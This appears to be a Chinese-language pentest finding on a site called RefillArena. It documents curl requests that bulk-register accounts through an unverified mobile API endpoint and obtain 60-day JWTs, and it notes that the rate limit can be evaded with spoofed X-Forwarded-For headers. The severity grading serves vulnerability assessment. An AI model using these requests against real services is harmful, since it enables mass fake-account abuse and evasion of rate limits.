# RefillArena App 端 /api/mobile/auth method=register —— 零验证码批量建号 + 60 天 JWT

## 一、前置条件
- 目标：RefillArena 系自研站（Next.js + NextAuth + MongoDB），App 端 API 前缀 `/api/mobile/*`
- 零账号、零 Cookie、零 reCAPTCHA token；无需邮箱收信能力，只需格式合法的邮箱
- 全部请求用 `curl --noproxy '*'` 直连（走代理会改变响应形态/触发风控）
- 与 Web 侧 `/api/register` 是两条独立代码路径：Web 侧只查 recaptchaToken 是否存在，App 侧完全不查

## 二、发现入口的方法：错误串 oracle
96 个前端 chunk 全量 grep `mobile/auth` / `Unsupported sign-in method` / `signInMethod` 均 0 命中，
说明该端点不在客户端 bundle 里（纯 App 用），只能靠错误串反推字段名：

```
POST /api/mobile/auth  {}                                  → 400 {"error":"Unsupported sign-in method"}
POST /api/mobile/auth  {"provider":"google"}               → 400 Unsupported sign-in method   ← 不是 provider
POST /api/mobile/auth  {"method":"__zzz__"}                → 400 Unsupported sign-in method   ← oracle 基线
POST /api/mobile/auth  {"method":"google"}                 → 401 {"error":"Sign-in could not be verified. Please try again."}  ← 合法分支
```

结论：判别字段是 `method`；固定串 `Unsupported sign-in method` 可作阴性基线，任何与它不同的回显都表示命中了真实分支。

## 三、逐步证明「没有验证环节」
校验顺序逐级推进，止于密码强度与邮箱唯一性 —— 全程没有任何验证码/邮箱验证关卡：

```
{"method":"register","name":"Mb Test","email":"<新邮箱>"}
  → 400 {"error":"Password must be at least 8 characters and include a number or symbol"}
{"method":"register",..., 已存在邮箱, 强密码}
  → 409 {"error":"An account with this email already exists. Sign in instead."}
```

## 四、建号并拿令牌（关键一包）

```bash
curl -sS --noproxy '*' -X POST https://<target>/api/mobile/auth \
  -H 'Content-Type: application/json' -H 'Origin: https://<target>' \
  -d '{"method":"register","name":"Mb Test","email":"mb<ts>@example.com","password":"Str0ng!Passw0rd#2026"}'
```

响应（HTTP 200 len≈330）：

```json
{"token":"eyJhbGciOiJIUzI1NiJ9...<REDACTED>",
 "user":{"name":"Mb Test","email":"mb<ts>@example.com","emailVerified":false}}
```

JWT payload 解码：

```json
{"email":"mb<ts>@example.com","sub":"<24位 ObjectId>","aud":"refillarena-app",
 "iat":1794256032,"exp":1799440032}
```
`exp - iat = 5184000s = 60 天`，`emailVerified=false` 但令牌照发。

## 五、证明令牌是活令牌（不是死 token）

```bash
curl -sS --noproxy '*' https://<target>/api/mobile/me -H "Authorization: Bearer <token>"
# 200 {"user":{"email":...,"emailVerified":false},"points":{"available":0,"lifetime":0},
#      "storeCredit":{"availableUsd":0}}
```

携带方案对照（只有 Bearer 有效）：
| 携带方式 | 结果 |
|---|---|
| `Authorization: Bearer <t>` | 200 |
| 不带 | 401 {"error":"Unauthorized"} |
| `x-auth-token` / `Cookie` / `?token=` | 401 |

## 六、判据 / 失败排查
- 成立：register 返回 200 + token，且 `/api/mobile/me` 200
- `400 Unsupported sign-in method`：字段名不是 `method`（换 provider / type / action 逐个试，或用 oracle 基线对比）
- `401 Sign-in could not be verified.`：落到了 oauth 分支，不是 register
- `409`：邮箱已注册，换新邮箱
- `429 "Too many accounts created from this network."`：同出口建号计数达 8 个/轮，按网络维度限流；
  该站 `/api/env` 回显真实出口信息且可伪造 X-Forwarded-For，可叠加换计数

## 七、边界（重要，别误判为 high）
- mass assignment 全阴性：8 变体（`role`/`isAdmin`/`emailVerified`/`points`/`storeCredit`/nested `user`/`$set`/`_id` 劫持）
  一律 HTTP 200，但 JWT payload 恒为 `{email, sub=服务端新生成 ObjectId, aud}`，
  `/api/mobile/me` 恒为 `emailVerified:false`、`points.available:0` → **不含提权**
- 该令牌打 `/api/users/me`、`/api/users/orders`、`/api/user/points` 均 401；读他人订单 order-details 得 404
- 实际收益 = 「批量创建独立身份 + 60 天免续期会话」，可作为后续业务验证的干净身份池，定级 medium
- 与同站另两条区分：`/api/register` 是 Web 面（伪造 recaptchaToken），本条是 App 面（连 token 字段都没有）